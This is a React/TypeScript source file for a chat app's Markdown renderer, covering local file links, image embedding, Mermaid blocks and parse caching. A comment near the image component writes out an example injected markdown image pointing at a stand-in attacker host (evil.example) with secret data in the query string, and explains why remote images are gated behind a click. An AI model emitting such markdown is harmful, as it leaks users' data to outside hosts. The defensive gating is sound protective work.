import { isValidElement, memo, useEffect, useMemo, useState, type AnchorHTMLAttributes, type ReactNode } from 'react'
import ReactMarkdown, { type Components } from 'react-markdown'
import { ImageOff } from 'lucide-react'
import { cn } from '@/lib/utils'
import { isLocalFileHref, isExternalUrl, parseLocalFileHref, candidateLinkPaths } from '@/lib/localFileLink'
import { probePathStat, readFileAsDataURL } from '@/api/workspace'
import { openExternalURL } from '@/api/runtime'
import { EXTERNAL_SRC_RE, candidateImagePaths } from '@/lib/markdownImageResolve'
import { resolveChatWorkspaceRoot } from '@/lib/chatWorkspaceRoot'
import { useFileViewerStore } from '@/stores/fileViewerStore'
import { MermaidBlock } from '@/components/chat/MermaidBlock'
import { getMarkdownNode, markdownCacheKey } from './markdownCache'
import { buildRehypePlugins, remarkPlugins } from './markdownPlugins'
import { parseSearchHighlightToken } from './rehypeSearchMark'

// The remark plugin list (gfm / emoji / breaks) lives in ./markdownPlugins
// as the single source shared with the chat-search plain-text projection —
// this file exports a component, so it must not also export non-components
// without breaking React Fast Refresh.

// The rehype pipeline (slug / highlight / external-links / optional search
// marks / sanitize) and its sanitize schema live in ./markdownPlugins — this
// file exports a component, so it must not also export non-components
// without breaking React Fast Refresh. The no-highlight list is built once
// per module load and shared by every non-search parse.
const rehypePlugins = buildRehypePlugins()

// --- Custom link component for local file navigation ---

type MarkdownLinkProps = AnchorHTMLAttributes<HTMLAnchorElement> & {
  node?: unknown
  workspaceRoot?: string | null
  /** Absolute path of the document the link is written in. When present
   *  (file-viewer markdown preview, paper artifacts), relative hrefs resolve
   *  against its directory first — markdown's own semantics — and fall back
   *  to the workspace root; absent (chat messages), the workspace root is
   *  the only base, exactly as before. */
  baseFilePath?: string | null
}

const MarkdownLink = ({ href, children, node: _node, workspaceRoot, baseFilePath, ...rest }: MarkdownLinkProps) => {
  // External URLs (http, https, mailto, ftp, …) must be dispatched to the
  // system browser. The Wails webview ignores `<a target="_blank">` or opens
  // it inside the webview, which cannot render arbitrary web pages. We render
  // a non-navigating anchor and route clicks through `openExternalURL`, which
  // calls `runtime.BrowserOpenURL` (open / xdg-open / Windows shell handler).
  if (isExternalUrl(href)) {
    return (
      <a
        href={href}
        {...rest}
        onClick={(e) => {
          e.preventDefault()
          openExternalURL(href!)
        }}
      >
        {children}
      </a>
    )
  }

  if (!isLocalFileHref(href)) {
    return <a href={href} {...rest}>{children}</a>
  }

  const handleClick = async () => {
    const { path, line } = parseLocalFileHref(href!)
    const rootPath = workspaceRoot || (await resolveChatWorkspaceRoot())
    const candidates = candidateLinkPaths(path, baseFilePath, rootPath)
    // No base to resolve against (root-less chat, relative href) — nothing
    // to open, matching the historical inert behavior.
    if (candidates.length === 0) return
    // A single candidate opens directly (a miss surfaces in the viewer, no
    // speculative probe spent). With both bases competing, the first
    // candidate IN ORDER that exists wins (document-relative first): only a
    // definitive "missing" advances the probe — an unreadable candidate
    // (too large, a directory, permission) or an "unknown" outcome keeps
    // the current one, so the viewer shows the real error and a same-named
    // workspace-root file never silently replaces the document-relative
    // one. When NO candidate exists, the first (markdown's semantics) opens.
    let target = candidates[0]!
    if (candidates.length > 1) {
      for (const candidate of candidates) {
        const existence = await probePathStat(candidate)
        if (existence === 'exists') {
          target = candidate
          break
        }
        if (existence === 'unknown') break
      }
    }
    if (line !== undefined) {
      useFileViewerStore.getState().openFileAtLine(target, line)
    } else {
      useFileViewerStore.getState().openFile(target)
    }
  }

  return (
    <span
      className="text-info hover:underline cursor-pointer"
      onClick={handleClick}
      role="link"
      tabIndex={0}
      onKeyDown={(e) => { if (e.key === 'Enter') void handleClick() }}
    >
      {children}
    </span>
  )
}

// --- Local image embedding for the file viewer ---
//
// The webview cannot load file:// or project-root-relative URLs, so images
// that live on disk are fetched as base64 data: URLs via the ReadFileAsDataURL
// RPC. Relative paths are resolved against the viewed markdown file's
// directory first, then against the workspace root as a fallback (this covers
// both the "image next to the .md" and "image path relative to repo root"
// conventions). External (http/https/data) URLs and absolute disk paths are
// left untouched.

/** 1×1 transparent PNG — used as a placeholder while a local image loads or
 *  when resolution fails, to avoid the broken-image icon flicker. */
const TRANSPARENT_PIXEL =
  'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII='

interface MarkdownImageProps {
  src?: string
  alt?: string
  title?: string
  baseFilePath?: string | null
  workspaceRoot?: string | null
}

// Remote HTTP(S) image srcs are NEVER fetched automatically: model-authored
// markdown is untrusted content, and an injected reference like
// `![x](https://evil.example/?d=secret)` would otherwise turn the webview into
// a tracking/exfiltration beacon the moment the message renders (each render
// issues a GET to the attacker-chosen origin). Such srcs render as a
// click-to-load placeholder instead; loading requires an explicit user
// gesture. data: URLs (inline bytes, no network fetch) and local workspace
// paths (resolved through the backend RPC into data: URLs) keep loading as
// before.
//
// The match deliberately covers more than a literal `https://` prefix: the
// webview's URL parser normalizes special-scheme spellings, so `https:/host`
// (one slash) resolves to the same remote origin, and a bare protocol-relative
// `//host` resolves against the page's scheme. All of these must hit the gate
// or the control is bypassable. The normalization also catches `\\host\path`
// (WHATWG parsing treats `\` as `/`), which gates UNC-shaped srcs behind the
// same click — a deliberate trade: a real UNC path still loads, but only
// after consent, never as an automatic cross-origin fetch.
const REMOTE_SRC_RE = /^(?:https?:|\/\/)/i

// Backslashes are normalized before matching — in special-scheme URL parsing
// (the webview page is served over http/wails scheme) `\` is treated as `/`,
// so `\\evil.com\x.png` is the protocol-relative `//evil.com/x.png`.
const isRemoteHTTPSrc = (src: string | undefined): boolean =>
  !!src && REMOTE_SRC_RE.test(src.replace(/\\/g, '/'))

function MarkdownImage({ src, alt, title, baseFilePath, workspaceRoot }: MarkdownImageProps) {
  const remote = isRemoteHTTPSrc(src)
  // Per-src consent keyed BY SRC: the click approves exactly this src, and a
  // changed src closes the gate in the same render — the invariant holds by
  // construction, not by effect ordering.
  const [allowedSrc, setAllowedSrc] = useState<string | null>(null)
  const gated = remote && allowedSrc !== src
  const resolved = useMarkdownImageSrc(
    gated ? undefined : src,
    baseFilePath,
    workspaceRoot,
  )
  if (gated) {
    return (
      <span
        data-testid="markdown-image-blocked"
        className="my-1 inline-flex max-w-full items-center gap-1.5 rounded border border-dashed border-border px-2 py-1 align-middle text-xs text-muted-foreground"
      >
        <ImageOff className="size-3.5 shrink-0" aria-hidden="true" />
        <span className="truncate">External image{src ? ` (${src})` : ''}</span>
        <button
          type="button"
          data-testid="markdown-image-load"
          title={src}
          className="shrink-0 cursor-pointer text-info hover:underline"
          onClick={() => setAllowedSrc(src ?? null)}
        >
          Load
        </button>
      </span>
    )
  }
  return <img src={resolved ?? TRANSPARENT_PIXEL} alt={alt} title={title} loading="lazy" />
}

/**
 * Hook that resolves a markdown image src. External/data URLs and unresolvable
 * relative paths are returned verbatim; local relative/absolute paths are
 * fetched as data URLs via the backend RPC, trying candidates in order.
 */
function useMarkdownImageSrc(
  src: string | undefined,
  baseFilePath: string | null | undefined,
  workspaceRoot: string | null | undefined,
): string | undefined {
  const [resolved, setResolved] = useState<string | undefined>(() =>
    // External/data URLs are stable — resolve synchronously on first render.
    src && EXTERNAL_SRC_RE.test(src) ? src : undefined,
  )

  useEffect(() => {
    if (!src) {
      setResolved(undefined)
      return
    }
    // External/data URLs pass through unchanged.
    if (EXTERNAL_SRC_RE.test(src)) {
      setResolved(src)
      return
    }
    // Local (relative or absolute disk) path — reset any previously resolved
    // value so the TRANSPARENT_PIXEL placeholder shows while the next image
    // loads, instead of briefly displaying the stale previous image when src
    // changes between two local images.
    setResolved(undefined)
    const candidates = candidateImagePaths(src, baseFilePath, workspaceRoot)
    if (candidates.length === 0) {
      // No base to resolve against — leave src as-is (will likely fail to load
      // in the webview, matching previous behavior).
      setResolved(src)
      return
    }

    let cancelled = false
    let idx = 0
    const tryNext = () => {
      if (cancelled || idx >= candidates.length) {
        if (!cancelled) setResolved(src)
        return
      }
      const candidate = candidates[idx++]!
      readFileAsDataURL(candidate)
        .then((dataUrl) => { if (!cancelled) setResolved(dataUrl) })
        .catch(() => { tryNext() })
    }
    tryNext()
    return () => { cancelled = true }
  }, [src, baseFilePath, workspaceRoot])

  return resolved
}

/**
 * Flatten a react-markdown `<code>` element's children into a plain string.
 * Mermaid source is normally a single text node, but rehype-highlight may
 * leave token spans behind — recurse through them to recover the raw text.
 */
function codeToString(children: ReactNode): string {
  if (children == null) return ''
  if (typeof children === 'string' || typeof children === 'number') return String(children)
  if (Array.isArray(children)) return children.map(codeToString).join('')
  if (isValidElement(children)) {
    return codeToString((children.props as { children?: ReactNode }).children)
  }
  return ''
}

/**
 * Intercepts fenced code blocks. A ```mermaid block is handed off to
 * {@link MermaidBlock} for interactive rendering; everything else renders as a
 * normal highlighted `<pre>` (the default react-markdown `<pre>` wrapper).
 */
const MarkdownPre: Components['pre'] = ({ children }) => {
  const child = Array.isArray(children) ? children[0] : children
  if (isValidElement(child)) {
    const props = child.props as { className?: string; children?: ReactNode }
    if (props.className && /language-mermaid/.test(props.className)) {
      return <MermaidBlock code={codeToString(props.children).replace(/\n$/, '')} />
    }
  }
  return <pre>{children}</pre>
}

function createMarkdownComponents(
  baseFilePath?: string | null,
  workspaceRoot?: string | null,
): Components {
  return {
    a: ((props: MarkdownLinkProps) => (
      <MarkdownLink {...props} baseFilePath={baseFilePath} workspaceRoot={workspaceRoot} />
    )) as Components['a'],
    pre: MarkdownPre,
    img: ({ src, alt, title, node: _node }) => (
      <MarkdownImage
        src={src}
        alt={alt}
        title={title}
        baseFilePath={baseFilePath}
        workspaceRoot={workspaceRoot}
      />
    ),
  }
}

// --- Markdown wrapper component ---

interface MarkdownProps {
  content: string
  className?: string
  compact?: boolean
  /** Absolute path of the markdown document being rendered. Relative image
   *  paths resolve against it first, and relative local-file LINKS try it
   *  (document dir) before the workspace root — markdown's own semantics. */
  baseFilePath?: string | null
  /** Workspace/project root used to resolve relative image paths and link
   *  hrefs as a fallback when they aren't found relative to the document. */
  workspaceRoot?: string | null
  /** Search-highlight token (opaque string from
   *  lib/rehypeSearchMark.buildSearchHighlightToken, threaded from the chat
   *  search context). When present, every query occurrence in the rendered
   *  markdown is wrapped in `<mark data-search-mark="hit|active">`; the
   *  token is part of the parse-cache key, so messages WITHOUT a token keep
   *  the exact pre-feature cache path (no re-parse) and only documents whose
   *  highlight state changed get a fresh parse. */
  searchHighlight?: string | null
}

// --- Parsed-markdown node cache ---------------------------------------------
//
// The bounded LRU of parsed render nodes lives in ./markdownCache (its own
// module: this file exports a component, so it must not also export
// non-components without breaking React Fast Refresh). Caching the mounted
// `<ReactMarkdown>` ELEMENT by (content, resolution variant) lets React bail
// out of re-rendering that subtree — an identical element carries an identical
// `props` object, so `beginWork` short-circuits and the parse never runs again.

/**
 * Markdown renderer.
 *
 * Memoized on its props so an unchanged `content` short-circuits before the
 * parse; a re-render that does happen still reuses the cached parse node, so
 * the remark/rehype pipeline never runs twice for the same input.
 */
export const Markdown = memo(
  function Markdown({
    content,
    className,
    compact,
    baseFilePath,
    workspaceRoot,
    searchHighlight,
  }: MarkdownProps) {
    const components = useMemo(
      () => createMarkdownComponents(baseFilePath, workspaceRoot),
      [baseFilePath, workspaceRoot],
    )
    // Two different documents must not share a parse node — relative image and
    // local-file resolution depend on the base path — so the variant (base file
    // + workspace root) is part of the key, not just the content. A highlight
    // token, when active, extends the key so each highlight state parses once
    // (and token-less renders keep the base key — see markdownCacheKey).
    const key = markdownCacheKey({ content, baseFilePath, workspaceRoot, searchHighlight })
    // The ACTIVE-match holder renders UNCACHED: its token carries this
    // document's active-occurrence rank, which changes on every next/prev —
    // caching it would allocate a fresh LRU entry per (document × rank) pair
    // and churn the bounded cache until the stable entries fall out (every
    // hit document would then re-parse when the search closes). Uncached, a
    // navigation step costs exactly one fresh parse — the newly active
    // document — and the LRU keeps only stable-state entries (token-less and
    // hit-only tokens). The prop-level memo below bails while the token is
    // unchanged, so a parked active document never re-parses either.
    const markOptions = searchHighlight
      ? parseSearchHighlightToken(searchHighlight) ?? undefined
      : undefined
    const holdsActiveMatch = (markOptions?.activeOccurrence ?? -1) >= 0
    const renderNode = () => (
      <ReactMarkdown
        remarkPlugins={remarkPlugins}
        rehypePlugins={markOptions ? buildRehypePlugins(markOptions) : rehypePlugins}
        components={components}
      >
        {content}
      </ReactMarkdown>
    )
    const body = holdsActiveMatch ? renderNode() : getMarkdownNode(key, renderNode)
    return (
      <div className={cn('prose prose-sm max-w-none', compact && 'prose-xs', className)}>
        {body}
      </div>
    )
  },
  (prev, next) =>
    prev.content === next.content &&
    prev.className === next.className &&
    prev.compact === next.compact &&
    prev.baseFilePath === next.baseFilePath &&
    prev.workspaceRoot === next.workspaceRoot &&
    prev.searchHighlight === next.searchHighlight,
)
